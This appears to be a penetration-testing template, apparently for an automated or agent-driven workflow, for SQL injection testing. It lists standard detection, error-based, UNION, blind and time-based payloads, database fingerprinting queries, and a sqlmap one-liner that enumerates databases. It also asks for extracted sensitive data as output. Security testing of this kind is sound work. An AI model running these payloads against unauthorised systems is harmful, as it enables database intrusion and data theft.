# Phase 2: SQL Injection Testing

## Goal Template

```
Target: {{ENDPOINT_URL}}
Parameter: {{PARAM_NAME}}

PREREQUISITE: Discovery found database-backed endpoint.

SQL INJECTION TESTS:

1. Detection
   - Single quote: '
   - Double quote: "
   - Comment: --
   - Boolean: ' OR '1'='1
   - Arithmetic: id=1 vs id=2-1

2. Error-based SQLi
   - ' AND 1=CONVERT(int,@@version)--
   - ' AND extractvalue(1,concat(0x7e,version()))--
   - ' AND updatexml(1,concat(0x7e,version()),1)--

3. Union-based SQLi
   - Determine column count: ORDER BY 1,2,3...
   - Find visible columns: UNION SELECT 1,2,3...
   - Extract data: UNION SELECT user(),database(),version()

4. Blind SQLi (Boolean)
   - ' AND 1=1-- (true)
   - ' AND 1=2-- (false)
   - ' AND SUBSTRING(user(),1,1)='r'--

5. Time-based Blind SQLi
   - ' OR SLEEP(5)--
   - ' OR pg_sleep(5)--
   - '; WAITFOR DELAY '0:0:5'--

6. Second-order SQLi
   - Register with payload in username
   - Check if payload executes on profile view

7. Database fingerprinting
   - MySQL: @@version, user(), database()
   - PostgreSQL: version(), current_user
   - MSSQL: @@version, db_name()
   - Oracle: banner from v$version

OUTPUT:
- Database type and version
- Current user and privileges
- Extracted sensitive data (tables, columns)
- Working sqlmap command
- Recommendations
```

## Quick Test

```bash
sqlmap -u "{{URL}}?{{PARAM}}=1" --batch --dbs
```
